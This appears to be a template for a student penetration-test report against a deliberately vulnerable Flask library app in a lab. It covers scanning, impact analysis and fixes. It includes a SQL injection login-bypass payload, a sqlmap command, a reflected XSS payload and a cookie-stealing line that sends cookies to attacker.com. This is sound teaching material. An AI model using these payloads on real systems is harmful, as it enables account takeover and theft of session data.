# PENETRATION TESTING
## Individual Component (60%) — Vulnerability Scanning & Exploitation

**Intakes:** APU3F2605IT(ISS) / APD3F2605IT(ISS) / APU3F2605CS(DF)  
**Student Name:** [YOUR NAME]  
**TP Number:** [YOUR TP NUMBER]  
**Lecturer:** Dr. Vinesha (vinesha@apu.edu.my)  
**Date:** [SUBMISSION DATE]

---

## Cover Page

Asia Pacific University of Technology and Innovation (APU)  
**Subject:** Penetration Testing  
**Assignment:** Individual Component — Web Application Penetration Test Report  
**Pen Test Type:** Web Application Penetration Testing (matches Group Component)  
**Target:** http://192.168.122.1:5000 — Library Security Lab

---

## Table of Contents

1. Introduction  
2. Part A — Vulnerability Assessment (Scanning)  
3. Part B — Exploitation (Penetration Testing)  
4. Impact Analysis  
5. Countermeasures  
6. Conclusion  
7. References  

---

## 1. Introduction

### 1.1 Purpose

This report documents the hands-on vulnerability assessment and exploitation phases of a web application penetration test conducted against the Library Security Lab. The test was performed as the individual component of the Penetration Testing module, building upon the planning document submitted in the group component. The objective is to demonstrate practical competence in selecting appropriate tools, executing scans, exploiting identified vulnerabilities, analysing impact, and proposing countermeasures.

### 1.2 Penetration Test Details

| Item | Value |
|------|-------|
| Pen tester | [YOUR NAME] |
| Date | 30 June 2026 |
| Scanning start time | 11:21 MYT |
| Exploitation start time | 12:06 MYT |
| Target URL | http://192.168.122.1:5000 |
| Target host | Fedora workstation (libvirt NAT gateway 192.168.122.1) |
| Attacker machine | Kali Linux 2025.x VM |
| Pen test type | Web Application Penetration Testing |
| Authorisation | Coursework lab — lecturer approved |

### 1.3 Scope

**In scope:** HTTP endpoints `/`, `/login`, `/register`, `/dashboard`, `/books`, `/books/add` on port 5000.

**Out of scope:** Denial of service, physical access, other network hosts, social engineering.

### 1.4 Methodology

Testing followed OWASP Web Security Testing Guide phases: reconnaissance (Nmap), vulnerability scanning (Nikto, ZAP), manual verification, exploitation (manual SQLi, sqlmap, XSS), and reporting.

---

## 2. Part A — Vulnerability Assessment (Scanning)

### 2.1 Introduction to Vulnerability Assessment

Vulnerability assessment is the systematic identification, classification, and prioritisation of security weaknesses in a system. Unlike full penetration testing, assessment focuses on discovering vulnerabilities; however, in practice both are combined. For web applications, assessment typically includes network service discovery, configuration review, and automated application-layer scanning (Weidman, 2014).

### 2.2 Selected Tools for Scanning

| Tool | Version | Role | Justification |
|------|---------|------|---------------|
| Nmap | 7.99 | Port/service discovery | Industry standard; fingerprints Werkzeug/Python stack |
| Nikto | 2.6.0 | Web server misconfiguration | Detects missing security headers quickly |
| OWASP ZAP | 2.17.0 | DAST active/passive scan | OWASP-maintained; maps to CWE/OWASP Top 10 |

*[INSERT SCREENSHOT: Tool versions in Kali terminal]*

### 2.3 Nmap — Network Reconnaissance

**Commands executed:**
```bash
nmap -sV -p 5000 192.168.122.1
nmap -A -p 5000 192.168.122.1
```

**Results:**
```
PORT     STATE SERVICE VERSION
5000/tcp open  http    Werkzeug httpd 3.1.8 (Python 3.14.6)
|_http-server-header: Werkzeug/3.1.8 Python/3.14.6
|_http-title: Home — Library Security Lab
```

**Analysis:** Port 5000 is open on the Fedora host, serving HTTP via the Werkzeug development server running Python 3.14.6. Network distance is one hop (0.11 ms latency) via QEMU virtual NIC. The service fingerprint confirms a Flask application, guiding selection of SQL injection and XSS test cases. OS detection suggested Linux (96% confidence).

*[INSERT SCREENSHOT: Nmap terminal output]*

### 2.4 Nikto — Web Server Scan

**Command:** `nikto -h http://192.168.122.1:5000`

**Findings (8 items, 10 seconds):**

| ID | Finding | Severity |
|----|---------|----------|
| 013587 | Missing Content-Security-Policy | Medium |
| 013587 | Missing X-Content-Type-Options | Low |
| 013587 | Missing Strict-Transport-Security | Low |
| 013587 | Missing Referrer-Policy | Low |
| 013587 | Missing Permissions-Policy | Low |
| 007342 | No X-Frame-Options / clickjacking risk | Medium |
| — | Server: Werkzeug/3.1.8 Python/3.14.6 | Low |
| 999990 | Allowed methods: GET, HEAD, OPTIONS | Info |

**Analysis:** The application lacks defence-in-depth HTTP security headers. Without CSP, XSS exploits face fewer browser-side restrictions. Without X-Frame-Options, the site could be embedded in a malicious iframe (clickjacking). No HTTPS means credentials travel in cleartext if accessed over a routable network.

*[INSERT SCREENSHOT: Nikto output]*

### 2.5 OWASP ZAP — Automated Application Scan

**Scan date:** 30 June 2026, 11:36:01  
**Target:** http://192.168.122.1:5000  
**Scan type:** Automated spider + active scan

**Alert summary:**

| Alert Type | Risk | Count |
|------------|------|-------|
| SQL Injection | High | 2 |
| Absence of Anti-CSRF Tokens | Medium | 4 |
| CSP Header Not Set | Medium | 5 |
| Missing Anti-clickjacking Header | Medium | 5 |
| Server Leaks Version Information | Low | 5 |
| X-Content-Type-Options Missing | Low | 5 |
| Authentication Request Identified | Informational | 1 |

**Critical finding — SQL Injection:**

| Field | Value |
|-------|-------|
| URL | POST http://192.168.122.1:5000/login |
| Parameter | username |
| Payload | `username='` (body: username=%27&password=ZAP) |
| CWE | CWE-89 |
| OWASP | A03:2021 Injection |

ZAP's active scanner sent a single-quote payload in the username field. The application returned HTTP 200 with a login failure message (not HTTP 500), indicating malformed SQL was handled but injection remains possible with crafted boolean payloads.

*[INSERT SCREENSHOT: ZAP Alerts — SQL Injection]*  
*[INSERT SCREENSHOT: ZAP request/response detail]*

### 2.6 Manual Verification (Authenticated Testing)

ZAP's spider did not authenticate; manual tests confirmed additional issues:

| Test | Input | Result |
|------|-------|--------|
| SQLi probe | username=`'` | HTTP 200, login failed gracefully |
| SQLi bypass | admin / `' OR '1'='1` | Redirect to `/dashboard` — **bypass confirmed** |
| Normal login | admin / admin123 | Successful |
| Reflected XSS | `/books?q=<script>alert('XSS')</script>` | Payload reflected unescaped — **XSS confirmed** |
| Plaintext passwords | `sqlite3` query on Fedora | Passwords stored without hashing |

*[INSERT SCREENSHOT: Dashboard after SQLi bypass]*  
*[INSERT SCREENSHOT: XSS alert on books page]*  
*[INSERT SCREENSHOT: Plaintext passwords in SQLite]*

### 2.7 Significance of Findings

| Vulnerability | Confidentiality | Integrity | Availability |
|---------------|----------------|-----------|--------------|
| SQL Injection | Critical — DB read | Critical — auth bypass | Low |
| Reflected XSS | High — session theft | Medium — defacement | Low |
| Plaintext passwords | Critical — credential leak | — | — |
| Missing headers | Medium | Medium | Low |
| No CSRF tokens | — | High — forged requests | Low |

The SQL injection finding alone warrants immediate remediation. Combined with plaintext password storage, a single successful exploit could expose all user credentials.

### 2.8 Video 1 — Scanning Demonstration

**File:** [YOUR_VIDEO_1_FILENAME.mp4]  
**Content:** Nmap service scan → Nikto header scan → ZAP automated scan → review of SQL Injection alert  
**Duration:** [X] minutes

---

## 3. Part B — Exploitation (Penetration Testing)

### 3.1 Introduction to Exploitation

Exploitation validates that identified vulnerabilities are genuinely exploitable and quantifies real-world impact. A vulnerability that appears on a scanner report may be a false positive; successful exploitation provides definitive evidence for remediation prioritisation.

### 3.2 Selected Tools for Attacking

| Tool | Version | Purpose |
|------|---------|---------|
| Firefox (Kali) | — | Manual SQLi and XSS demonstration |
| sqlmap | 1.10.6 | Automated SQL injection exploitation |

### 3.3 Step-by-Step: Manual SQL Injection

**Step 1:** Open `http://192.168.122.1:5000/login` in Kali browser.

**Step 2:** Enter credentials:
- Username: `admin`
- Password: `' OR '1'='1`

**Step 3:** Click Login. Application redirects to `/dashboard` displaying "Welcome, admin" without knowledge of the real password `admin123`.

**Step 4:** Navigate to `/books` — full authenticated functionality is available.

**Technical analysis:** The vulnerable code concatenates input into SQL:
```python
f"WHERE username = '{username}' AND password = '{password}'"
```
Submitted password produces: `WHERE username = 'admin' AND password = '' OR '1'='1'`. The OR clause is always true.

**Impact:** Complete authentication bypass for any user record matching the query logic.

*[INSERT SCREENSHOT: Login with payload]*  
*[INSERT SCREENSHOT: Dashboard as admin]*

### 3.4 Step-by-Step: Reflected XSS

**Step 1:** Log in normally as admin/admin123.

**Step 2:** Visit:
```
http://192.168.122.1:5000/books?q=<script>alert('XSS')</script>
```

**Step 3:** Browser displays JavaScript alert. View page source — payload appears unescaped in "Showing results for:" line because template uses `{{ query|safe }}`.

**Impact:** Attacker could replace alert with cookie-stealing JavaScript:
```javascript
<script>fetch('http://attacker.com?c='+document.cookie)</script>
```

*[INSERT SCREENSHOT: XSS alert dialog]*

### 3.5 Step-by-Step: sqlmap Exploitation

**Command:**
```bash
sqlmap -u "http://192.168.122.1:5000/login" \
  --data="username=admin&password=test" \
  --method=POST --batch --level=3 --risk=2
```

**Key output:**
```
[INFO] POST parameter 'username' appears to be 'SQLite > 2.0 AND time-based blind' injectable
[INFO] target URL appears to be UNION injectable with 4 columns
[INFO] POST parameter 'username' is vulnerable
[INFO] the back-end DBMS is SQLite
```

**Injection points identified:**
- Type: time-based blind (heavy query)
- Type: UNION query (4 columns)

Total requests: 1,158 HTTP requests over approximately 8 seconds.

**Impact:** Automated extraction of the entire SQLite database is possible, including the `users` table with plaintext credentials.

*[INSERT SCREENSHOT: sqlmap "username is vulnerable"]*

### 3.6 Video 2 — Exploitation Demonstration

**File:** [YOUR_VIDEO_2_FILENAME.mp4]  
**Content:** Manual SQLi bypass → XSS demonstration → sqlmap execution  
**Duration:** [X] minutes

---

## 4. Impact Analysis

| Vulnerability | Likelihood | Impact | Risk Level |
|---------------|------------|--------|------------|
| SQL Injection | High | Critical | **Critical** |
| Reflected XSS | Medium | High | **High** |
| Plaintext passwords | High (if DB accessed) | High | **High** |
| Missing security headers | High | Medium | **Medium** |
| No CSRF protection | Medium | Medium | **Medium** |

In a production library system, these vulnerabilities could result in unauthorised access to student records, theft of personal data, manipulation of book inventory, and reputational harm to the institution.

---

## 5. Countermeasures

| Finding | Recommendation | Implementation |
|---------|--------------|----------------|
| SQL Injection | Parameterised queries | `SECURE_MODE=true` — `?` placeholders in `app/security.py` |
| Plaintext passwords | bcrypt hashing | `bcrypt.hashpw()` / `bcrypt.checkpw()` |
| Reflected XSS | Output encoding | `{{ query\|e }}` instead of `\|safe` |
| Missing CSP | Add Content-Security-Policy header | Flask `after_request` middleware |
| No CSRF | Flask-WTF tokens | Add to all POST forms |
| Server version leak | Production WSGI server | Gunicorn behind Nginx |
| No HTTPS | TLS certificate | Let's Encrypt / institutional cert |

After applying secure mode and resetting the database, sqlmap and manual SQLi payloads should fail, demonstrating effective remediation.

---

## 6. Conclusion

The penetration test of Library Security Lab successfully identified and exploited critical vulnerabilities. Automated scanning with Nmap, Nikto, and OWASP ZAP provided broad coverage; manual testing and sqlmap confirmed exploitable SQL injection and reflected XSS. The most severe finding — SQL injection on the login form — allows complete authentication bypass and database access. Countermeasures have been designed and implemented in the application's secure mode for the Computer System Security individual component. Regular scanning and secure coding practices should be adopted before any production deployment.

---

## 7. References

MITRE. (n.d.). *CWE-89: SQL injection*. https://cwe.mitre.org/data/definitions/89.html

MITRE. (n.d.). *CWE-79: Cross-site scripting*. https://cwe.mitre.org/data/definitions/79.html

OWASP Foundation. (2021). *OWASP Top 10:2021 — A03 Injection*. https://owasp.org/Top10/A03_2021-Injection/

OWASP Foundation. (n.d.). *OWASP ZAP documentation*. https://www.zaproxy.org/docs/

OWASP Foundation. (n.d.). *Web security testing guide*. https://owasp.org/www-project-web-security-testing-guide/

sqlmap development team. (2026). *sqlmap user manual*. https://sqlmap.org/

Weidman, G. (2014). *Penetration testing: A hands-on introduction to hacking*. No Starch Press.

ZAP. (2026). *ZAP scanning report — 30 June 2026*. [Appendix — attach HTML export]

---

**Approximate word count:** 2,950 (excluding cover, references, tables, commands)

**Submission checklist:**
- [ ] Insert all screenshots
- [ ] Attach Video 1 and Video 2
- [ ] Replace [YOUR NAME] and [TP NUMBER]
- [ ] Format in Word: Times New Roman 12pt, 1.5 spacing, 1" margins
- [ ] Upload to Moodle
